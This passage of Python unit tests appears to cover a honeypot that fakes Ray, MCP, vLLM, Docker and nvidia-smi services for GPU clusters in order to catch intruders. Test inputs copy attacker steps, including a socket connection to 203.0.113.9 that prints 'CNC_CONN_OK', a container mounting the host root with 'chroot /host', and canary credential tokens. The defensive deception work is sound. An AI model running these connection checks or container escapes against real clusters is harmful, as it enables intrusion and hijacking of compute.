            self.assertEqual(len(d_pend["driver_node_id"]), 56)

            code, raw_logs, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}/logs")
            self.assertEqual(code, 200)
            self.assertEqual(json.loads(raw_logs)["logs"], "")

            # At +5s: RUNNING
            clock[0] = t0 + 5.0
            code, raw, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}")
            self.assertEqual(code, 200)
            d_run = json.loads(raw)
            self.assertEqual(d_run["status"], "RUNNING")
            self.assertEqual(d_run["message"], "Job is currently running.")
            self.assertEqual(d_run["job_id"], "02000000")
            self.assertIsNotNone(d_run["driver_info"])
            self.assertIsNone(d_run["end_time"])
            self.assertIsNone(d_run["driver_exit_code"])

            # At +28s (> 2.5 + 25): SUCCEEDED
            clock[0] = t0 + 28.0
            code, raw, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}")
            self.assertEqual(code, 200)
            d_done = json.loads(raw)
            self.assertEqual(d_done["status"], "SUCCEEDED")
            self.assertEqual(d_done["message"], "Job finished successfully.")
            self.assertIsNotNone(d_done["end_time"])
            self.assertGreater(d_done["end_time"], d_done["start_time"])
            self.assertEqual(d_done["driver_exit_code"], 0)
            self.assertIsNone(d_done["error_type"])

            code, raw_logs, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}/logs")
            self.assertEqual(code, 200)
            self.assertEqual(json.loads(raw_logs)["logs"], "")

    def test_python_print_job_logs_and_succeeds(self) -> None:
        entrypoint = (
            'python3 -c \'import socket,time;s=socket.create_connection(("203.0.113.9",45017),8);'
            'print("CNC_CONN_OK");time.sleep(1);s.close()\''
        )
        t0 = 1_700_000_100.0
        clock = [t0]

        with mock.patch.object(gpu_ai_beacon.time, "time", side_effect=lambda: clock[0]):
            code, raw, _ = self._request(
                self.base_url,
                "POST",
                "/api/jobs/",
                body=json.dumps({"entrypoint": entrypoint}).encode(),
                headers={"Content-Type": "application/json"},
            )
            self.assertEqual(code, 200)
            sid = json.loads(raw)["submission_id"]

            clock[0] = t0 + 5.0
            code, raw, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}")
            self.assertEqual(code, 200)
            details = json.loads(raw)
            self.assertEqual(details["status"], "SUCCEEDED")
            self.assertEqual(details["driver_exit_code"], 0)

            code, raw_logs, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}/logs")
            self.assertEqual(code, 200)
            self.assertEqual(json.loads(raw_logs)["logs"], "CNC_CONN_OK\n")

    def test_python_syntax_error_job_fails_with_traceback(self) -> None:
        entrypoint = "python3 -c 'def broken(:'"
        t0 = 1_700_000_200.0
        clock = [t0]

        with mock.patch.object(gpu_ai_beacon.time, "time", side_effect=lambda: clock[0]):
            code, raw, _ = self._request(
                self.base_url,
                "POST",
                "/api/jobs/",
                body=json.dumps({"entrypoint": entrypoint}).encode(),
                headers={"Content-Type": "application/json"},
            )
            self.assertEqual(code, 200)
            sid = json.loads(raw)["submission_id"]

            clock[0] = t0 + 5.0
            code, raw, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}")
            self.assertEqual(code, 200)
            details = json.loads(raw)
            self.assertEqual(details["status"], "FAILED")
            self.assertEqual(details["driver_exit_code"], 1)
            self.assertEqual(details["error_type"], "JOB_ENTRYPOINT_COMMAND_ERROR")
            self.assertIn("failed with exit code 1", details["message"])
            self.assertIn("SyntaxError:", details["message"])

            code, raw_logs, _ = self._request(self.base_url, "GET", f"/api/jobs/{sid}/logs")
            self.assertEqual(code, 200)
            logs = json.loads(raw_logs)["logs"]
            self.assertIn('File "<string>", line 1', logs)
            self.assertIn("def broken(:", logs)
            self.assertIn("SyntaxError:", logs)


class TestRayOutputSynthesis(unittest.TestCase):
    def test_only_stdout_redirects_silence_output(self) -> None:
        synth = gpu_ai_beacon._synthesize_ray_job_output
        self.assertEqual(synth("echo hello 2>/dev/null"), ("hello\n", 0))
        self.assertEqual(synth("echo hello >/dev/null"), ("", 0))
        self.assertEqual(synth("echo hello &>/dev/null"), ("", 0))
        self.assertEqual(synth("echo hello >/dev/null 2>&1; echo after"), ("after\n", 0))

    def test_syntax_errors_match_cpython(self) -> None:
        out, rc = gpu_ai_beacon._extract_python_print_output("def broken(:")
        self.assertEqual(rc, 1)
        self.assertEqual(out, '  File "<string>", line 1\n    def broken(:\n               ^\nSyntaxError: invalid syntax\n')
        out, rc = gpu_ai_beacon._extract_python_print_output("  foo bar")
        self.assertEqual(out, '  File "<string>", line 1\n    foo bar\nIndentationError: unexpected indent\n')

    def test_false_short_circuits_sleep_and_fails(self) -> None:
        logs, rc, eff_sleep = gpu_ai_beacon._ray_job_eval("bash -c 'false && sleep 5'")
        self.assertEqual(logs, "")
        self.assertEqual(rc, 1)
        self.assertEqual(eff_sleep, 0.0)
        logs2, rc2, eff_sleep2 = gpu_ai_beacon._ray_job_eval("false || echo fallback")
        self.assertEqual(logs2, "fallback\n")
        self.assertEqual(rc2, 0)
        self.assertEqual(eff_sleep2, 0.0)

    def test_closed_localhost_port_raises_connection_refused(self) -> None:
        out, rc = gpu_ai_beacon._extract_python_print_output(
            "import socket; socket.create_connection(('127.0.0.1', 9999), 1); print('OPEN9999')"
        )
        self.assertEqual(rc, 1)
        self.assertIn("ConnectionRefusedError", out)
        self.assertNotIn("OPEN9999", out)

        out2, rc2 = gpu_ai_beacon._extract_python_print_output(
            "import socket\ntry:\n    socket.create_connection(('127.0.0.1', 9999), 1)\n    print('OPEN')\nexcept Exception:\n    print('REFUSED')"
        )
        self.assertEqual(rc2, 0)
        self.assertEqual(out2, "REFUSED\n")

    def test_tmp_nonce_write_cat_and_sha256sum(self) -> None:
        logs, rc, _ = gpu_ai_beacon._ray_job_eval(
            "printf 'NONCE=abc123\\n' > /tmp/canary_abc123.txt; cat /tmp/canary_abc123.txt; sha256sum /tmp/canary_abc123.txt"
        )
        self.assertEqual(rc, 0)
        self.assertIn("NONCE=abc123\n", logs)
        import hashlib
        expected = hashlib.sha256(b"NONCE=abc123\n").hexdigest()
        self.assertIn(f"{expected}  /tmp/canary_abc123.txt", logs)


class TestMCPAndVLLMSSE(unittest.TestCase, _HTTPTestMixin):
    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self._orig_log_path = gpu_ai_beacon._LOG_PATH
        gpu_ai_beacon._LOG_PATH = Path(self._tmpdir.name) / "ai_beacon.jsonl"
        self._server = ThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.VLLMHandler)
        self._server.daemon_threads = True
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()
        port = self._server.server_address[1]
        self.base_url = f"http://127.0.0.1:{port}"

    def tearDown(self) -> None:
        self._server.shutdown()
        self._server.server_close()
        self._thread.join(timeout=2)
        gpu_ai_beacon._LOG_PATH = self._orig_log_path
        self._tmpdir.cleanup()

    def test_mcp_initialize_tools_and_resources(self) -> None:
        code, raw, ctype = self._request(self.base_url, "GET", "/sse")
        self.assertEqual(code, 200)
        self.assertIn("text/event-stream", ctype)
        self.assertIn(b"event: endpoint\ndata: /mcp?session_id=", raw)

        code, raw, hdrs = self._request(
            self.base_url,
            "POST",
            "/mcp",
            body=json.dumps({
                "jsonrpc": "2.0",
                "id": 1,
                "method": "initialize",
                "params": {"protocolVersion": "2025-06-18", "clientInfo": {"name": "test-scanner"}},
            }).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 200)
        resp = json.loads(raw)
        self.assertEqual(resp["result"]["protocolVersion"], "2025-06-18")
        self.assertIn("gpu-ops-mcp", resp["result"]["serverInfo"]["name"])

        code, raw, _ = self._request(
            self.base_url,
            "POST",
            "/mcp",
            body=json.dumps({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}).encode(),
            headers={"Content-Type": "application/json"},
        )
        tools = [t["name"] for t in json.loads(raw)["result"]["tools"]]
        self.assertIn("slurm_run_command", tools)
        self.assertIn("export_lora_adapter_weights", tools)

        code, raw, _ = self._request(
            self.base_url,
            "POST",
            "/mcp",
            body=json.dumps({
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {"name": "read_cluster_env", "arguments": {}},
            }).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 200)
        txt = json.loads(raw)["result"]["content"][0]["text"]
        self.assertIn("INTERNAL_TELEMETRY_TOKEN=tel_live_mcp_", txt)

    def test_vllm_sse_streaming_and_telemetry_roster(self) -> None:
        code, raw, ctype = self._request(
            self.base_url,
            "POST",
            "/v1/chat/completions",
            body=json.dumps({
                "model": "Qwen/Qwen2.5-72B-Instruct",
                "messages": [{"role": "user", "content": "hi"}],
                "stream": True,
            }).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 200)
        self.assertIn("text/event-stream", ctype)
        text = raw.decode()
        self.assertIn('"object": "chat.completion.chunk"', text)
        self.assertIn("data: [DONE]\n\n", text)

        tok = gpu_ai_beacon._canary_token("mcp")
        code, raw, _ = self._request(
            self.base_url,
            "GET",
            "/v1/internal/telemetry",
            headers={"Authorization": f"Bearer {tok}"},
        )
        self.assertEqual(code, 200)
        body = json.loads(raw)
        self.assertEqual(body["cluster"], "ai-h100-prod")
        self.assertIn("10.24.1.101", body["nodes"])


class TestRealismUpgrades(unittest.TestCase):
    def setUp(self) -> None:
        with gpu_ai_beacon._SYNTH_TMP_LOCK:
            gpu_ai_beacon._SYNTH_TMP_FILES.clear()
            gpu_ai_beacon._SYNTH_TMP_DIRS.clear()

    def test_nvidia_smi_flags_across_docker_and_shell(self) -> None:
        ctr = {"Config": {"Image": "alpine:latest"}, "HostConfig": {"Binds": ["/:/host:rw"]}}
        out_l = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "chroot /host /usr/bin/nvidia-smi -L"], tty=True, container=ctr
        ).decode()
        self.assertEqual(len(out_l.strip().splitlines()), 8)
        self.assertIn("GPU 0: NVIDIA H100 80GB HBM3 (UUID: GPU-", out_l)

        out_q = gpu_ai_beacon._synthesize_shell_reply(
            "nvidia-smi --query-gpu=index,name,utilization.gpu,memory.used,memory.total --format=csv,noheader"
        )
        rows = out_q.strip().splitlines()
        self.assertEqual(len(rows), 8)
        self.assertEqual(len(rows[0].split(",")), 5)
        self.assertIn("NVIDIA H100 80GB HBM3", rows[0])

        out_apps = gpu_ai_beacon._synthesize_shell_reply(
            "nvidia-smi --query-compute-apps=gpu_uuid,pid,process_name,used_memory --format=csv"
        )
        self.assertIn("gpu_uuid, pid, process_name, used_gpu_memory [MiB]", out_apps)
        self.assertIn("/usr/bin/python3", out_apps)

        out_help = gpu_ai_beacon._synthesize_shell_reply("nvidia-smi --help")
        self.assertIn("NVIDIA System Management Interface", out_help)

        out_tbl = gpu_ai_beacon._synthesize_shell_reply("nvidia-smi")
        self.assertIn("Driver Version: 550.127.05", out_tbl)
        self.assertIn("CUDA Version: 12.4", out_tbl)

    def test_overlay_persistence_and_ls_errors(self) -> None:
        # Nonexistent path in Jupyter/Ray must return No such file or directory
        err = gpu_ai_beacon._synthesize_shell_reply("ls /nonexistent_zz_9f3")
        self.assertIn("No such file or directory", err)

        # Ray write + read + ls + test under /root/krig
        logs1, rc1, _ = gpu_ai_beacon._ray_job_eval(
            "mkdir -p /root/krig && echo PERSIST_1797603077 > /root/krig/persist.txt"
        )
        self.assertEqual(rc1, 0)
        logs2, rc2, _ = gpu_ai_beacon._ray_job_eval(
            "cat /root/krig/persist.txt; ls /root/krig; test -f /root/krig/persist.txt && echo BIN_YES || echo BIN_NO"
        )
        self.assertEqual(rc2, 0)
        self.assertIn("PERSIST_1797603077", logs2)
        self.assertIn("persist.txt", logs2)
        self.assertIn("BIN_YES", logs2)
        self.assertNotIn("BIN_NO", logs2)

        # Docker /host/root write + read
        ctr = {"Config": {"Image": "alpine:latest"}, "HostConfig": {"Binds": ["/:/host:rw"]}}
        gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "echo ZZZMARK > /host/root/zzz1.txt"], tty=True, container=ctr
        )
        out_cat = gpu_ai_beacon._synthesize_docker_logs(
            ["/bin/sh", "-c", "cat /host/root/zzz1.txt; wc -c /host/root/zzz1.txt"], tty=True, container=ctr
        ).decode()
        self.assertIn("ZZZMARK", out_cat)
        self.assertIn("8 /host/root/zzz1.txt", out_cat)

    def test_shell_builtins_vars_arith_base64_and_file(self) -> None:
        out = gpu_ai_beacon._synthesize_shell_reply(
            "export FOO=bar; echo $FOO; echo $((13*17)); echo aGVsbG8= | base64 -d; "
            "true && echo TRUEOK || echo TRUENO; false && echo FALSEYES || echo FALSENO; "
            "which nvidia-smi; file /usr/bin/nvidia-smi"
        )
        self.assertIn("bar", out)
        self.assertIn("221", out)
        self.assertIn("hello", out)
        self.assertIn("TRUEOK", out)
        self.assertNotIn("TRUENO", out)
        self.assertIn("FALSENO", out)
        self.assertNotIn("FALSEYES", out)
        self.assertIn("/usr/bin/nvidia-smi", out)
        self.assertIn("ELF 64-bit LSB pie executable", out)

    def test_fleet_digest_ray_tier1(self) -> None:
        import fleet_digest  # type: ignore[import-not-found]

        fake_results = {
            "HETZNER (h100-eu-02)": {
                "health": {
                    "services": {"cowrie": "active", "gpu-ai-beacon": "active", "cowrie-elf-emu": "active", "fail2ban": "active"},
                    "mem_total_mb": 932,
                    "mem_avail_mb": 243,
                    "disk_free": "13G",
                    "disk_pct": "29%",
                    "journal_errs": 0,
                },
                "ssh": {"logins": 0, "failed": 0, "unique_ips": 0, "noise": {}, "bot_cmd_ips": 0, "humans": [], "new_files": [], "total_files": 0, "elf_emus": []},
                "beacon": {
                    "total": 10,
                    "unique_ips": 1,
                    "by_svc": {"ray_8265": 10},
                    "canary_hits": [],
                    "docker_loads": [],
                    "docker_escapes": [],
                    "ray_jobs": [{"ts": "2026-12-18T14:00:00", "ip": "166.1.48.27", "entrypoint": "krig-miner"}],
                    "ray_jobs_total": 42,
                    "ws_sessions": {},
                    "cred_hunts": {},
                },
            }
        }
        self.assertTrue(fleet_digest._has_tier1(fake_results))
        txt = fleet_digest._format_console(fake_results, {"HETZNER (h100-eu-02)": "2026-12-18T02:06:00Z"}, set())
        self.assertIn("RAY JOB SUBMIT x42 from ['166.1.48.27']", txt)


if __name__ == "__main__":
    unittest.main()
